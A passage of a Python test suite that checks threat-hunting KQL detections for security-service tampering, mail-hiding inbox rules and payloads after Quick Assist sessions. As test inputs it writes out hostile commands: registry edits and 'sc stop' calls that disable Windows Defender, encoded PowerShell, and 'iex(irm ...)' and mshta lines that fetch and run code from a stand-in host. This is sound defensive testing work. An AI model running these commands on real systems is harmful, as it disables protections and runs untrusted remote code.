                r'reg.exe add "HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" /v "Start" /t REG_DWORD /d 0x4 /f']:
        assert edrk_kql([drop, edrk_proc(cmd, 5)]) == [("Security Service Stopped", "high")], cmd
        assert edrk_kql([edrk_proc(cmd, 5)]) == [], cmd  # never alone
        assert edrk_kql([drop, edrk_proc(cmd, 29)]), cmd
        assert edrk_kql([drop, edrk_proc(cmd, 31)]) == [], cmd  # outside the window
        assert edrk_kql([drop, edrk_proc(cmd, 5, dev="d2")]) == [], cmd  # another device
        assert edrk_kql([edrk_drop(EDRK_TEMP + "a.sys", 6), edrk_proc(cmd, 5)]) == [], cmd  # wrong order
    assert edrk_kql([drop, edrk_svc("svc", EDRK_TEMP + "qwhzkd.sys", 1)]) == [(EDRK_USER, "critical")]
    assert edrk_kql([drop, edrk_svc("svc", EDRK_DRIVERS + "qwhzkd.sys", 1)]) == [("Kernel Driver Installed", "medium")]
    # many drops before one follow-up are still one row
    assert len(edrk_kql([edrk_drop(EDRK_TEMP + f"{i}.sys") for i in range(50)] + [edrk_proc("sc stop WinDefend", 2)])) == 1


def test_edr_killer_benign():
    mpksl = r"C:\ProgramData\Microsoft\Windows Defender\Definition Updates\{0A1B}\MpKslDrv.sys"
    vendor = edrk_drop(EDRK_TEMP + "vendor.sys")
    for events in [
        [edrk_svc("KslD", EDRK_DRIVERS + r"wd\KslD.sys")],
        [edrk_svc("MpKsl0a1b2c3d", mpksl)],
        [edrk_svc("MpKsl0a1b2c3d", mpksl.replace("C:", r"\Device\HarddiskVolume3").replace("MpKslDrv", "MpKsl0a1b2c3d"))],
        [edrk_drop(r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.1-0\Drivers\WdFilter.sys"), edrk_svc("print", EDRK_DRIVERS + "print.sys", 2)],
        [vendor],  # vendor installer, nothing else
        [vendor, edrk_svc("KslD", EDRK_DRIVERS + r"wd\KslD.sys", 3), edrk_svc("MpKsl0a1b2c3d", mpksl, 4)],
        [vendor, edrk_svc("KslD", r"system32\drivers\wd\KslD.sys", 3), edrk_svc("KslD", r"\SystemRoot\System32\drivers\wd\KslD.sys", 3),
         edrk_svc("KslD", r"\??\C:\Windows\System32\drivers\wd\KslD.sys", 3), edrk_svc("WdFilter", EDRK_DRIVERS + r"wd\WdFilter.sys", 3, stype=2),
         edrk_svc("KslD", r"\Device\HarddiskVolume3\Windows\System32\drivers\wd\KslD.sys", 3)],
        [vendor, edrk_proc("fltmc instances -f WdFilter", 1), edrk_proc("powershell Stop-Process -Name notepad", 1),
         edrk_proc(r"reg add HKLM\SYSTEM\CurrentControlSet\Services\WinDefend /v Start /t REG_DWORD /d 2 /f", 1),
         edrk_proc(r"reg add HKLM\SYSTEM\CurrentControlSet\Services\Spooler /v Start /t REG_DWORD /d 4 /f", 1)],
        [edrk_drop(mpksl), edrk_svc("print", EDRK_DRIVERS + "print.sys", 2)],
        [edrk_drop(r"C:\Windows\System32\DriverStore\Temp\{1f}\nic.sys"), edrk_svc("nic", EDRK_DRIVERS + "nic.sys", 1)],  # PnP staging
        [edrk_svc("nic", EDRK_DRIVERS + "nic.sys")],
        [vendor, edrk_svc("agent", r"C:\ProgramData\Vendor\agent.exe", 1, stype=16), edrk_svc("agent", r"C:\ProgramData\Vendor\agent.exe", 1, stype="16")],
        [edrk_drop(EDRK_TEMP + "vendor.sys", action="FileDeleted"), edrk_proc("sc stop WinDefend", 1)],
        [vendor, edrk_proc("sc stop Spooler", 1), edrk_proc("net stop wuauserv", 1), edrk_proc("taskkill /im notepad.exe", 1),
         edrk_proc("sc query WinDefend", 1), edrk_proc("sc config WinDefend start= auto", 1)],
        [edrk_proc("sc stop Spooler")],
        [edrk_proc("fltmc filters")], [edrk_proc("fltmc instances -f WdFilter")], [edrk_proc("fltmc unload ProcMon24")], [edrk_proc("fltmc load WdFilter")],
        [edrk_proc(r"reg query HKLM\SYSTEM\CurrentControlSet\Services\WdFilter\Instances")],
        [edrk_proc(r"reg delete HKLM\SYSTEM\CurrentControlSet\Services\OldBackupFlt\Instances /f")],
    ]:
        assert edrk_kql(events) == [], events
    cpuz = edrk_svc("cpuz159", EDRK_TEMP + "cpuz159_x64.sys")
    assert edrk_kql([cpuz]) and not edrk_kql([cpuz], _read(EDRK_REL).replace("let ExcludedServices = dynamic([]);", 'let ExcludedServices = dynamic(["CPUZ159"]);'))


# ---------- T1564.008 inbox rule that hides mail (KQL) ----------
INBOXRULE_KQL = "kql/defense-evasion/inbox-rule-hides-mail.kql"
INBOXRULE_HIGH = ("Catch-All Rule with Junk Name Hides Mail", "high")
INBOXRULE_UNPROVEN = ("Junk-Named Rule Hides Mail, Conditions or Name Not Confirmed", "medium")
INBOXRULE_MOVE = ("Junk-Named Rule Moves Mail to Another Folder, No Conditions Logged", "medium")
INBOXRULE_WORDS = ("Junk-Named Rule Hides Money or Security Mail", "medium")
INBOXRULE_PUNCT = ("Punctuation-Named Rule Hides Selected Mail", "medium")
INBOXRULE_NAMED = ("Catch-All Rule with Ordinary Name Hides Mail", "medium")


def inboxrule_kql(op, props, user="v@x.com", kql=None):
    """Emulate the hunt for one OfficeActivity row; props = the Name/Value pairs of Parameters or OperationProperties."""
    kql = kql or _read(INBOXRULE_KQL)
    assert kql, "inbox rule KQL hunt missing"
    # \p{..} is RE2 only; Python's Unicode-aware [\W_] is the same set for these samples
    rx = {k: v.replace(r"[^\p{L}\p{N}]", r"[\W_]") for k, v in re.findall(r'let (\w+Rx) = @"(.*?)";', kql)}
    ops, allowed, delete_params = (_kql_list(kql, n) for n in ("RuleOps", "AllowedUsers", "DeleteParams"))
    short = int(re.search(r"let ShortName = (\d+);", kql).group(1))
    _pin(kql, "\n| where Operation in~ (RuleOps)", "\n| where not(UserId in~ (AllowedUsers))",
         "\nlet Lookback = 14d;", "\n| where TimeGenerated >= ago(Lookback)\n", '\n| where OfficeWorkload =~ "Exchange"\n',
         '\n| where tostring(Props.RuleOperation) !~ "RemoveMailboxRule"',
         "\n| where isnotempty(Signal)\n", "extend PName = tostring(P.Name),", "Props = make_bag(bag_pack(PName, PValue)),",
         "Folder = tostring(Props.MoveToFolder)\n",
         'mv-apply P = todynamic(iff(Operation =~ "UpdateInboxRules", tostring(OperationProperties), Parameters)) on (',
         r'PValue = trim(@"[\s\[\]{}]+", tostring(P.Value))',
         'make_set_if(strcat(PName, "=", PValue), PName matches regex ConditionRx and strlen(PValue) > 1 and PValue !in~ ("False", "null"))',
         'countif((PName in~ (DeleteParams) and PValue =~ "True") or (PName =~ "RuleActions" and replace_regex(PValue, FalseActionRx, "") matches regex "(?i)delete")) > 0',
         r'coalesce(tostring(Props.Name), tostring(Props.RuleName), tostring(split(tostring(Props.Identity), "\\")[-1]))',
         'strlen(RuleName) between (1 .. ShortName) or RuleName matches regex PunctuationRx',
         'or (isempty(RuleName) and (bag_has_key(Props, "Name") or bag_has_key(Props, "RuleName")))',
         "Hides = Deletes or Folder matches regex RareFolderRx",
         "Moves = isnotempty(Folder) or tostring(Props.RuleActions) matches regex MoveActionRx",
         'Confirmed = Operation =~ "New-InboxRule" or (Operation =~ "UpdateInboxRules" and isnotempty(RuleName))',
         "CatchAll = array_length(Conditions) == 0",
         'JunkName and CatchAll and Hides and Confirmed, "%s"' % INBOXRULE_HIGH[0],
         'JunkName and CatchAll and Hides, "%s"' % INBOXRULE_UNPROVEN[0],
         'JunkName and CatchAll and Moves, "%s"' % INBOXRULE_MOVE[0],
         'JunkName and Hides and tostring(Conditions) matches regex HideWordRx, "%s"' % INBOXRULE_WORDS[0],
         'RuleName matches regex PunctuationRx and Hides, "%s"' % INBOXRULE_PUNCT[0],
         'CatchAll and Hides and Operation =~ "New-InboxRule", "%s"' % INBOXRULE_NAMED[0],
         'Severity = iff(JunkName and CatchAll and Hides and Confirmed, "high", "medium")')
    if op.lower() not in ops or user.lower() in allowed:
        return None
    bag = {k: re.sub(r"^[\s\[\]{}]+|[\s\[\]{}]+$", "", str(v)) for k, v in props.items()}
    if bag.get("RuleOperation", "").lower() == "removemailboxrule":
        return None
    conds = [f"{k}={v}" for k, v in bag.items()
             if re.search(rx["ConditionRx"], k) and len(v) > 1 and v.lower() not in ("false", "null")]
    actions, folder = bag.get("RuleActions", ""), bag.get("MoveToFolder", "")
    deletes = any(k.lower() in delete_params and v.lower() == "true" for k, v in bag.items()) \
        or bool(re.search("(?i)delete", re.sub(rx["FalseActionRx"], "", actions)))
    name = bag.get("Name") or bag.get("RuleName") or bag.get("Identity", "").split("\\")[-1]
    junk = 1 <= len(name) <= short or bool(re.search(rx["PunctuationRx"], name)) or (not name and ("Name" in bag or "RuleName" in bag))
    hides = deletes or bool(re.search(rx["RareFolderRx"], folder))
    moves = bool(folder) or bool(re.search(rx["MoveActionRx"], actions))
    new = op.lower() == "new-inboxrule"
    confirmed = new or (op.lower() == "updateinboxrules" and bool(name))
    if junk and not conds and hides:
        return INBOXRULE_HIGH if confirmed else INBOXRULE_UNPROVEN
    if junk and not conds and moves:
        return INBOXRULE_MOVE
    if junk and hides and re.search(rx["HideWordRx"], str(conds)):
        return INBOXRULE_WORDS
    if re.search(rx["PunctuationRx"], name) and hides:
        return INBOXRULE_PUNCT
    if not conds and hides and new:
        return INBOXRULE_NAMED
    return None


def test_inbox_rule_kql_attacks():
    new, set_, upd = "New-InboxRule", "Set-InboxRule", "UpdateInboxRules"
    stop = {"StopProcessingRules": "True", "Force": "True", "AlwaysDeleteOutlookRulesBlob": "False"}
    cases = [
        # Reco: names a, c, cc, d, V and "..."; Delete, PermanentDelete or Move to Archive
        *[(new, {"Name": n, "DeleteMessage": "True", **stop}, INBOXRULE_HIGH) for n in ("a", "c", "cc", "d", "V")],
        (new, {"Name": "...", "MarkAsRead": "True", "DeleteMessage": "True", **stop}, INBOXRULE_HIGH),
        (new, {"Name": "d", "PermanentDelete": "True", **stop}, INBOXRULE_HIGH),
        (new, {"Name": "a", "MoveToFolder": "Archive", **stop}, INBOXRULE_HIGH),
        ("new-inboxrule", {"Name": "a", "MoveToFolder": r"v@x.com:\Archive"}, INBOXRULE_HIGH),
        (new, {"Name": ".......", "MoveToFolder": "RSS Feeds"}, INBOXRULE_HIGH),
        (new, {"Name": "___", "MoveToFolder": r"v\RSS Subscriptions"}, INBOXRULE_HIGH),
        (new, {"Name": "x", "MoveToFolder": "Conversation History"}, INBOXRULE_HIGH),
        (new, {"Name": "x", "MoveToFolder": "Junk E-mail"}, INBOXRULE_HIGH),
        (new, {"Name": "x", "MoveToFolder": "Deleted Items"}, INBOXRULE_HIGH),
        (new, {"Name": "", "DeleteMessage": "True"}, INBOXRULE_HIGH),
        (new, {"Name": "  ", "SoftDeleteMessage": "True"}, INBOXRULE_HIGH),
        # not conditions: other actions, exceptions, conditions switched off, and values that match all mail
        (new, {"Name": "a", "DeleteMessage": "True", "ForwardTo": "evil@example.net", "Mailbox": "v", "Priority": "1",
               "MarkImportance": "Low", "ApplyCategory": "Red", "DomainController": "dc01"}, INBOXRULE_HIGH),
        (new, {"Name": "a", "DeleteMessage": "True", "ExceptIfFrom": "evil@example.net"}, INBOXRULE_HIGH),
        (new, {"Name": "a", "DeleteMessage": "True", "HasAttachment": "False", "From": ""}, INBOXRULE_HIGH),
        (new, {"Name": "a", "DeleteMessage": "True", "FromAddressContainsWords": "@"}, INBOXRULE_HIGH),
        # Outlook / Outlook on the web shape (Reco only)
        (upd, {"RuleName": "cc", "RuleCondition": "", "RuleActions": "DeleteMessage; StopProcessingRules"}, INBOXRULE_HIGH),
        (upd, {"RuleName": "c", "RuleActions": "PermanentDelete"}, INBOXRULE_HIGH),
        (upd, {"RuleName": "V", "RuleCondition": "[]", "RuleActions": '[{"ActionType":"PermanentDelete"}]'}, INBOXRULE_HIGH),
        (upd, {"RuleName": "V", "RuleActions": "MoveToFolder"}, INBOXRULE_MOVE),
        (upd, {"RuleName": "", "RuleActions": "DeleteMessage"}, INBOXRULE_UNPROVEN),
        # Set-InboxRule logs only what changed
        (set_, {"Identity": r"v\a", "DeleteMessage": "True"}, INBOXRULE_UNPROVEN),
        (set_, {"Identity": r"v\Newsletters", "Name": ".", "MoveToFolder": "Archive"}, INBOXRULE_UNPROVEN),
        # localised folder name or a custom folder
        (new, {"Name": "a", "MoveToFolder": "Archiv"}, INBOXRULE_MOVE),
        # junk name with conditions that hide replies about money or passwords
        (new, {"Name": "..", "SubjectOrBodyContainsWords": "invoice;payment;password", "DeleteMessage": "True"}, INBOXRULE_WORDS),
        (upd, {"RuleName": "z", "RuleCondition": "SubjectContains: MFA", "RuleActions": "DeleteMessage"}, INBOXRULE_WORDS),
        *[(new, {"Name": "z", "SubjectContainsWords": f"your {w} now", "DeleteMessage": "True"}, INBOXRULE_WORDS)
          for w in ("invoice", "payment", "payroll", "password", "phishing", "fraud", "hacked", "wire", "bank", "MFA")],
        # punctuation-only name aimed at one supplier or topic
        (new, {"Name": ".", "From": "ap@supplier.com", "MoveToFolder": "RSS Feeds", "MarkAsRead": "True", **stop}, INBOXRULE_PUNCT),
        (new, {"Name": "..", "FromAddressContainsWords": "supplier.com", "DeleteMessage": "True"}, INBOXRULE_PUNCT),
        (new, {"Name": ".", "SubjectOrBodyContainsWords": "remittance;ACH;W-2", "MoveToFolder": "Conversation History"}, INBOXRULE_PUNCT),
        # ordinary name, everything deleted
        (new, {"Name": "Mail cleanup", "DeleteMessage": "True"}, INBOXRULE_NAMED),
        (new, {"Name": "Newsletters", "MoveToFolder": "RSS Feeds"}, INBOXRULE_NAMED),
    ]
    for op, props, want in cases:
        assert inboxrule_kql(op, props) == want, (op, props, inboxrule_kql(op, props))


def test_inbox_rule_kql_benign():
    cases = [
        ("New-InboxRule", {"Name": "Newsletters", "From": "news@example.com", "MoveToFolder": "Newsletters"}),
        ("UpdateInboxRules", {"RuleOperation": "RemoveMailboxRule", "RuleName": "a", "RuleActions": '[{"ActionType":"Delete"}]'}),  # clean-up
        ("New-InboxRule", {"Name": "Newsletters", "From": "news@example.com", "MoveToFolder": "Archive"}),
        ("New-InboxRule", {"Name": "move all to Projects", "MoveToFolder": "Projects"}),
        ("New-InboxRule", {"Name": "a", "DeleteMessage": "False", "MarkAsRead": "True"}),
        ("New-InboxRule", {"Name": "Read all", "DeleteMessage": "False"}),
        ("UpdateInboxRules", {"RuleName": "a", "RuleActions": "DeleteMessage=False; MarkAsRead=True"}),
        ("UpdateInboxRules", {"RuleName": "a", "RuleActions": "DeleteMessage: False"}),
        ("New-InboxRule", {"Name": "HR", "FromAddressContainsWords": "hr@example.com", "MoveToFolder": "Archive"}),
        ("New-InboxRule", {"Name": ".", "From": "ap@supplier.com", "MoveToFolder": "Suppliers"}),  # not a hiding folder
        ("New-InboxRule", {"Name": "CI", "SubjectContainsWords": "build passed", "DeleteMessage": "True"}),
        ("New-InboxRule", {"Name": "Рассылка", "From": "news@example.com", "DeleteMessage": "True"}),  # not punctuation
        ("New-InboxRule", {"Name": "Project mail", "MoveToFolder": "Project Archive"}),
        ("New-InboxRule", {"Name": "vip", "MarkImportance": "High"}),
        ("New-InboxRule", {"FromMessageId": "AAMk123", "DeleteMessage": "True"}),
        # a named rule changed later: its conditions are simply not in the log
        ("Set-InboxRule", {"Identity": r"v\Newsletters", "DeleteMessage": "True"}),
        ("Set-InboxRule", {"Identity": r"v\17012345678901234567", "MoveToFolder": "Archive"}),
        ("Set-InboxRule", {"DeleteMessage": "True"}),  # name not logged is not an empty name
        ("UpdateInboxRules", {"RuleActions": "DeleteMessage"}),
        ("UpdateInboxRules", {"RuleName": "Newsletters", "RuleActions": "DeleteMessage"}),
        ("Remove-InboxRule", {"Identity": r"v\a"}),
    ]
    for op, props in cases:
        assert inboxrule_kql(op, props) is None, (op, props, inboxrule_kql(op, props))
    # allowlisted migration service account
    attack = ("New-InboxRule", {"Name": "a", "DeleteMessage": "True"})
    kql = _read(INBOXRULE_KQL).replace("let AllowedUsers = dynamic([]);", 'let AllowedUsers = dynamic(["svc-migrate@x.com"]);')
    assert inboxrule_kql(*attack, user="SVC-Migrate@x.com", kql=kql) is None
    assert inboxrule_kql(*attack, kql=kql) == INBOXRULE_HIGH


def test_inbox_rule_kql_condition_parameters():
    # New-InboxRule parameter names: every condition counts, no action or exception does
    rx = re.search(r'let ConditionRx = @"(.*?)";', _read(INBOXRULE_KQL)).group(1)
    for p in ("AnyCategory AssignedCategories BodyContainsWords BulkCategory FlaggedForAction From FromAddressContainsWords "
              "FromSubscription HasAttachment HasClassification HeaderContainsWords MessageTypeMatches MyNameInCcBox MyNameInToBox "
              "MyNameInToOrCcBox MyNameNotInToBox ReceivedAfterDate ReceivedBeforeDate RecipientAddressContainsWords SentOnlyToMe "
              "SentTo SubjectContainsWords SubjectOrBodyContainsWords WithImportance WithinSizeRangeMinimum WithSensitivity RuleCondition").split():
        assert re.search(rx, p), p
    for p in ("AlwaysDeleteOutlookRulesBlob ApplyCategory ApplySystemCategory ClearCategories ClearFlag CompleteFlag Confirm "
              "CopyToFolder DeleteMessage DeleteSystemCategory DisplayAlert DomainController ExceptIfFrom ExceptIfHasAttachment "
              "FlagMessage Force ForwardAsAttachmentTo ForwardTo Identity Mailbox MarkAsRead MarkImportance MoveToFolder Name "
              "PermanentDelete PinMessage PlaySound Priority RedirectTo SendTextMessageNotificationTo SoftDeleteMessage "
              "StopProcessingRules WhatIf RuleName RuleActions").split():
        assert not re.search(rx, p), p


# ---------- TH-KQL-0013 Quick Assist session followed by a payload (Defender XDR) ----------
QASP_REL = "kql/command-and-control/quick-assist-session-payload.kql"
QASP_RUNTIME = "Script Runtime from User-Writable Path"


def qasp_proc(t, image, cmd="", orig=None, dev="ws1"):
    name = image.rpartition("\\")[2]
    return {"t": t, "file": name, "path": image, "cmd": cmd or image, "orig": name if orig is None else orig, "dev": dev}


def qasp_reg(t, data, key="Run", dev="ws1", action="RegistryValueSet"):
    return {"t": t, "key": r"HKEY_CURRENT_USER\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Windows\CurrentVersion" + "\\" + key, "data": data, "dev": dev, "action": action}


def qasp_kql(events, src=None):
    """Emulate the Quick Assist KQL hunt; returns [(device, session start, severity, kinds, first signal, last signal)]. t is minutes."""
    kql = src or _read(QASP_REL)
    assert kql, "Quick Assist KQL hunt missing"
    rx = dict(re.findall(r'let (\w+Rx) = @"(.*?)";', kql))
    runtimes, context, excluded = (_kql_list(kql, n) for n in ("RuntimeNames", "ContextTools", "ExcludedDevices"))
    window = int(re.search(r"let SessionWindow = (\d+)m;", kql).group(1))
    _pin(kql,  # the rules below are copied by hand
        '| where FileName =~ "QuickAssist.exe" and not(DeviceName in~ (ExcludedDevices))',
        '| sort by DeviceId asc, QaTime asc',
        'SessionStart = row_window_session(QaTime, 1d, SessionWindow, DeviceId != prev(DeviceId))',
        'IsRuntime = FolderPath matches regex UserPathRx and (FileName matches regex RuntimeFileRx or ProcessVersionInfoOriginalFileName in~ (RuntimeNames))',
        'Staged = not(FileName matches regex RuntimeFileRx) or FolderPath matches regex KbFolderRx',
        'FileName =~ "msiexec.exe" and ProcessCommandLine matches regex MsiRx, "MSI from User-Writable Path"',
        'ProcessCommandLine matches regex NltestRx, "Domain Discovery (nltest)"',
        'ProcessCommandLine matches regex TaskRx and ProcessCommandLine has "onlogon" and ProcessCommandLine matches regex UserPathRx, "Logon Task to User-Writable Path"',
        f'IsRuntime, "{QASP_RUNTIME}"',
        'FileName in~ (ContextTools), "Context"',
        f'Alone = Kind != "Context" and (Kind != "{QASP_RUNTIME}" or Staged)',
        '| where ActionType == "RegistryValueSet" and RegistryKey matches regex RunKeyRx',
        '| where (RegistryValueData matches regex UserPathRx or RegistryValueData matches regex ScriptRx) and not(RegistryValueData matches regex KnownRunRx)',
        '| project DeviceId, QaTime = Timestamp, QaAccount = AccountName',
        'let ProcessSignals = DeviceProcessEvents\n| where Timestamp > ago(Lookback)\n| where DeviceId in ((Sessions | distinct DeviceId))\n',
        'let RunKeySignals = DeviceRegistryEvents\n| where Timestamp > ago(Lookback)\n| where DeviceId in ((Sessions | distinct DeviceId))\n',
        '| where isnotempty(Kind)\n',
        '| project Timestamp, DeviceId, DeviceName, Kind, Alone, Detail = strcat(Timestamp, " | ", FolderPath, " | ", ProcessCommandLine);',
        '| project Timestamp, DeviceId, DeviceName, Kind = "Run Key to User-Writable Path or Script", Alone = true, Detail = strcat(Timestamp, " | ", RegistryValueName, " = ", RegistryValueData);',
        'union ProcessSignals, RunKeySignals\n| join kind=inner Sessions on DeviceId\n',
        'Evidence = array_sort_asc(make_set_if(Detail, Alone, 100))',  # in time order; ordinary runtimes cannot push a payload out
        'Context = array_sort_asc(make_set_if(Detail, not(Alone), 50))',
        'AloneCount = countif(Alone)\n',
        '| where Timestamp between (QaTime .. (QaTime + SessionWindow))',
        'Signals = make_set_if(Kind, Kind != "Context")',
        'by DeviceId, DeviceName, SessionStart',
        '| where AloneCount > 0',
        'FirstSignal = minif(Timestamp, Kind != "Context")', 'LastSignal = maxif(Timestamp, Kind != "Context")',
        'Severity = case(SignalCount >= 3, "critical", SignalCount == 2, "high", "medium")')
    starts, session, rows = [], {}, {}
    for e in sorted((e for e in events if e.get("file", "").lower() == "quickassist.exe" and e["dev"].lower() not in excluded), key=lambda e: (e["dev"], e["t"])):
        prev = starts[-1] if starts and starts[-1][0] == e["dev"] else None
        session[e["dev"], e["t"]] = session[prev] if prev and e["t"] - prev[1] <= window else e["t"]
        starts.append((e["dev"], e["t"]))
    for e in events:
        if "data" in e:
            d = e["data"]
            hit = (e["action"] == "RegistryValueSet" and re.search(rx["RunKeyRx"], e["key"])
                   and (re.search(rx["UserPathRx"], d) or re.search(rx["ScriptRx"], d)) and not re.search(rx["KnownRunRx"], d))
            kind = alone = "Run Key to User-Writable Path or Script" if hit else None
        else:
            f, cmd, named = e["file"].lower(), e["cmd"], re.search(rx["RuntimeFileRx"], e["file"])
            kind = ("MSI from User-Writable Path" if f == "msiexec.exe" and re.search(rx["MsiRx"], cmd)
                    else "Domain Discovery (nltest)" if re.search(rx["NltestRx"], cmd)
                    else "Logon Task to User-Writable Path" if re.search(rx["TaskRx"], cmd) and re.search(r"(?i)\bonlogon\b", cmd) and re.search(rx["UserPathRx"], cmd)
                    else QASP_RUNTIME if re.search(rx["UserPathRx"], e["path"]) and (named or e["orig"].lower() in runtimes)
                    else "Context" if f in context else None)
            alone = kind != "Context" and (kind != QASP_RUNTIME or not named or re.search(rx["KbFolderRx"], e["path"]))
        if not kind:
            continue
        for dev, t in starts:
            if dev == e["dev"] and 0 <= e["t"] - t <= window:
                row = rows.setdefault((dev, session[dev, t]), [set(), False, []])
                row[1] = row[1] or bool(alone)
                if kind != "Context":
                    row[0].add(kind)
                    row[2].append(e["t"])
    return [(dev, s, "critical" if len(k) >= 3 else "high" if len(k) == 2 else "medium", sorted(k), min(ts), max(ts)) for (dev, s), (k, alone, ts) in sorted(rows.items()) if alone]


QASP_QA = r"C:\Program Files\WindowsApps\MicrosoftCorporationII.QuickAssist_2.0.30.0_x64__8wekyb3d8bbwe\QuickAssist.exe"
QASP_SYS = "C:\\Windows\\System32\\"
QASP_LOCAL = "C:\\Users\\bob\\AppData\\Local\\"


def _qasp_msi(t, path=r"C:\Users\bob\Downloads\z2026v.msi", dev="ws1"):
    return qasp_proc(t, QASP_SYS + "msiexec.exe", f'"C:\\Windows\\System32\\msiexec.exe" /i "{path}" ', dev=dev)


def _qasp_one(*events):  # events after a Quick Assist start at t=0 -> (severity, kinds) or None
    rows = qasp_kql([qasp_proc(0, QASP_QA), *events])
    assert len(rows) <= 1, rows
    return rows[0][2:4] if rows else None


def test_quick_assist_unit42_timeline():
    # Minutes after 16:48:21. The /TR value is inferred: the report prints the command without one.
    got = _qasp_one(_qasp_msi(3), qasp_reg(3.5, QASP_LOCAL + r"PanelClient\Connect.cmd"),
                    qasp_proc(3.7, QASP_SYS + "schtasks.exe", rf"schtasks.exe /Create /TN PanelClient /SC ONLOGON /DELAY 0000:45 /TR {QASP_LOCAL}PanelClient\Connect.cmd"),
                    _qasp_msi(5.6, r"C:\Users\bob\Downloads\nv26.msi"),
                    qasp_proc(7, QASP_LOCAL + r"71nxNvWHFeDs\support_rt\core.exe", orig="node.exe"),
                    qasp_proc(12, QASP_SYS + "nltest.exe", "nltest /dclist:"), qasp_proc(12.5, QASP_SYS + "klist.exe", "klist"))
    assert got and got[0] == "critical" and len(got[1]) == 5, got


def test_quick_assist_single_signals():
    for e in [
        *[qasp_proc(5, QASP_SYS + "msiexec.exe", "msiexec " + a) for a in (r"/iC:\Users\eva\a.msi", r"-i C:\Users\eva\a.msi /qn", r'/package "C:\Users\eva\My Files\a.msi"',
                                                                         r"/a C:\Users\eva\a.msi", r"/fvomus C:\Windows\Temp\a.msi", r'"/i" "C:\Users\eva\a.msi"')],
        _qasp_msi(5), _qasp_msi(5, r"C:\ProgramData\x\a.msi"), qasp_proc(5, QASP_SYS + "msiexec.exe", r"msiexec /qn /i C:\Users\bob\AppData\Local\Temp\a.msi"),
        qasp_proc(5, QASP_LOCAL + r"x\core.exe", orig="node.exe"), qasp_proc(5, r"C:\Users\bob\Downloads\update.exe", orig="python.exe"),
        *[qasp_proc(5, r"C:\Users\bob\AppData\Roaming\x\update.exe", orig=o) for o in ("bun.exe", "pythonw.exe", "java.exe", "javaw.exe")],
        qasp_proc(5, r"C:\Users\bob\AppData\Roaming\KB5034441\bun.exe"), qasp_proc(5, r"C:\Users\bob\AppData\Roaming\KB5034441\bin\javaw.exe"),
        qasp_reg(5, QASP_LOCAL + r"PanelClient\Connect.cmd"), qasp_reg(5, r"%LocalAppData%\PanelClient\PanelClient.exe", key="RunOnce"),
        *[qasp_reg(5, rf"D:\tools\a.{x}") for x in "cmd bat vbs vbe js jse wsf hta ps1".split()],
        *[qasp_reg(5, d) for d in ["powershell -w hidden -enc SQBFAFgA", 'powershell.exe -c "iex(irm https://x.test/a)"', "mshta https://x.test/a", "cmd /c start /min pwsh -enc SQBFAFgA",
                                   r'"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -enc SQBFAFgA']],
        qasp_proc(5, QASP_SYS + "schtasks.exe", r'schtasks /create /tn x /tr "C:\Users\bob\AppData\Roaming\x.exe" /sc onlogon'),
        qasp_proc(5, QASP_SYS + "nltest.exe", "nltest.exe /domain_trusts /all_trusts"), qasp_proc(5, QASP_SYS + "cmd.exe", "cmd /c nltest /dclist:corp.local"),
    ]:
        got = _qasp_one(e)
        assert got and got[0] == "medium" and len(got[1]) == 1, (e, got)
    assert _qasp_one(_qasp_msi(5), _qasp_msi(6), _qasp_msi(7))[0] == "medium"  # repeats of one kind do not raise severity
    assert _qasp_one(_qasp_msi(5), qasp_proc(9, QASP_SYS + "nltest.exe", "nltest /dclist:"))[0] == "high"


def test_quick_assist_sessions():
    def qa(t, dev="ws1"):
        return qasp_proc(t, QASP_QA, dev=dev)
    assert [r[1] for r in qasp_kql([qa(0), qa(0.1), qa(0.3), _qasp_msi(4)])] == [0]  # several processes, one session
    assert [r[1] for r in qasp_kql([qa(0), qa(50), _qasp_msi(70)])] == [0]  # a late restart keeps the session open
    assert [r[1] for r in qasp_kql([qa(0), _qasp_msi(5), qa(300), _qasp_msi(305)])] == [0, 300]
    assert qasp_kql([qa(10), _qasp_msi(5)]) == []  # payload before the session
    assert qasp_kql([qa(0), _qasp_msi(59)])
    assert qasp_kql([qa(0), _qasp_msi(61)]) == []
    assert qasp_kql([qa(0), _qasp_msi(5, dev="ws2")]) == []
    assert qasp_kql([_qasp_msi(5)]) == []
    ip = QASP_SYS + "ipconfig.exe"  # context tools do not move the signal times
    assert qasp_kql([qa(0), qasp_proc(2, ip), _qasp_msi(5), _qasp_msi(8), qasp_proc(9, ip)])[0][4:] == (5, 8)
    assert [r[0] for r in qasp_kql([qa(0), qa(1, "ws2"), _qasp_msi(5), _qasp_msi(5, dev="ws2")])] == ["ws1", "ws2"]
    allowed = _read(QASP_REL).replace("let ExcludedDevices = dynamic([]);", 'let ExcludedDevices = dynamic(["WS1"]);')
    assert '"WS1"' in allowed and [r[0] for r in qasp_kql([qa(0), qa(1, "ws2"), _qasp_msi(5), _qasp_msi(5, dev="ws2")], allowed)] == ["ws2"]


def test_quick_assist_developers():
    dev = [qasp_proc(5, p, orig=o) for p, o in [
        (QASP_LOCAL + r"Programs\Python\Python312\python.exe", "python.exe"), (QASP_LOCAL + r"Programs\Python\Python312\pythonw.exe", "pythonw.exe"),
        (r"C:\Users\bob\.pyenv\python3.12.exe", "python.exe"), (r"C:\Users\bob\AppData\Local\Microsoft\WindowsApps\python3.exe", "python.exe"),
        (QASP_LOCAL + r"Python\pythoncore-3.14-64\python3.14t.exe", "python.exe"),
        (r"C:\Users\bob\src\app\.venv\Scripts\python.exe", "py.exe"), (r"C:\Users\bob\AppData\Roaming\nvm\v20.1.0\node.exe", "node.exe"),
        (r"C:\Users\bob\.bun\bin\bun.exe", "bun.exe"), (r"C:\Users\bob\.bun\bin\bunx.exe", "bun.exe"), (r"C:\Users\bob\.jdks\jbr-17\bin\java.exe", "java.exe")]]
    context = [qasp_proc(6, QASP_SYS + f, c) for f, c in [("ipconfig.exe", "ipconfig /all"), ("tasklist.exe", "tasklist"), ("klist.exe", "klist"), ("whoami.exe", "whoami /all")]]
    for e in dev + context:
        assert _qasp_one(e) is None, e
    assert _qasp_one(*dev, *context) is None
    assert _qasp_one(*dev, _qasp_msi(9))[0] == "high"  # an ordinary runtime counts once something else fits


def test_quick_assist_benign():
    one = r"C:\Users\bob\AppData\Local\Microsoft\OneDrive"
    for e in [
